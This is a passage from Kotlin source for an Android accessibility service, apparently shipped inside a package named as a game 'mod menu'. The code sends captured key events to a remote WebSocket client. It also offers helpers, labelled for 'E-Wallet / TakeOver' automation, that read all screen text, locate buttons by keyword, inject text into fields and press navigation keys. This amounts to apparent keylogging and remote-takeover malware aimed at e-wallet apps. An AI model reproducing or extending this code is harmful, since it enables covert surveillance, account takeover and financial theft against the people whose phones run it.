            if (key != android.view.KeyEvent.KEYCODE_UNKNOWN) {
                com.ff.modmenu.pro.WsClient.getInstance(this)
                    .sendStr("RESP:KEYEVENT:$pkgKey|$name|$label")
            }
        } catch (e: Exception) {}
        return false
    }

    // ── Public helpers used by AutomationController (E-Wallet / TakeOver) ──
    fun automationRoot(): AccessibilityNodeInfo? = try { rootInActiveWindow } catch (e: Exception) { null }

    fun automationFindNodes(keywords: List<String>): List<AccessibilityNodeInfo> {
        val root = automationRoot() ?: return emptyList()
        val out = ArrayList<AccessibilityNodeInfo>()
        val deque = ArrayDeque<AccessibilityNodeInfo>()
        deque.add(root)
        while (deque.isNotEmpty()) {
            val n = deque.removeFirst()
            val txt = ((n.text?.toString() ?: "") + " " + (n.contentDescription?.toString() ?: "")).lowercase()
            if (keywords.any { txt.contains(it) } && (n.isClickable || n.parent?.isClickable == true)) {
                out.add(if (n.isClickable) n else n.parent!!)
            }
            for (i in 0 until n.childCount) n.getChild(i)?.let { deque.add(it) }
        }
        return out
    }

    fun automationAllText(): String {
        val root = automationRoot() ?: return ""
        return try { extractAllText(root) } catch (e: Exception) { "" }
    }

    fun automationClick(node: AccessibilityNodeInfo) {
        try { clickNodeWithGesture(node) } catch (e: Exception) {}
    }

    fun automationSetText(node: AccessibilityNodeInfo, value: String): Boolean {
        return try {
            val args = android.os.Bundle()
            args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, value)
            node.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args)
        } catch (e: Exception) { false }
    }

    fun automationFindEditable(): AccessibilityNodeInfo? {
        val root = automationRoot() ?: return null
        val deque = ArrayDeque<AccessibilityNodeInfo>()
        deque.add(root)
        while (deque.isNotEmpty()) {
            val n = deque.removeFirst()
            if (n.isEditable && n.isFocused) return n
            for (i in 0 until n.childCount) n.getChild(i)?.let { deque.add(it) }
        }
        return null
    }

    fun automationPressBack() {
        try { performGlobalAction(GLOBAL_ACTION_BACK) } catch (e: Exception) {}
    }

    fun automationPressHome() {
        try { performGlobalAction(GLOBAL_ACTION_HOME) } catch (e: Exception) {}
    }

    override fun onDestroy() {
        instance = null
        try { unregisterReceiver(actionReceiver) } catch (e: Exception) {}
        super.onDestroy()
    }
}
